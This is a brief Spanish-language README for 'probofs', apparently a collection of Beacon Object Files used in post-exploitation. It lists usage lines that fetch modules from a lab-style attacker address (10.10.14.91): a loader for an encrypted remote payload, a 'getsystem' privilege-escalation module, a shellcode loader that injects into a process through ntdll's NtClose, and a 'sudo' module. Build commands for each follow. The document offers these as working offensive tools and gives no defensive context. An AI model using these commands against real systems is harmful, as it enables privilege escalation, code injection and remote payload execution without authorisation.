# probofs
bofs pro

## BOF PRO
- Ejemplo de uso: bof:http://10.10.14.91/loader.x64.o 10.10.14.91:80/cipher.bin/key.bin
- Ejemplo de uso: bof:http://10.10.14.91/getsystem.x64.o
- Ejemplo de uso: bof:http://10.10.14.91/shellcodeloader.x64.o 6220/ntdll.dll/NtClose/10.10.14.91:80/shellcode.bin
- Ejemplo de uso: bof:http://10.10.14.91/sudo.x64.o

## BUILDS

- se compila asi: ./buid.sh loader.c loader.x64.o
- se compila asi: ./buid.sh getsystem.c getsystem.x64.o
- se compila asi: ./buid.sh shellcodeloader.c shellcodeloader.x64.o
- se compila asi: ./buid.sh sudo.c sudo.x64.o
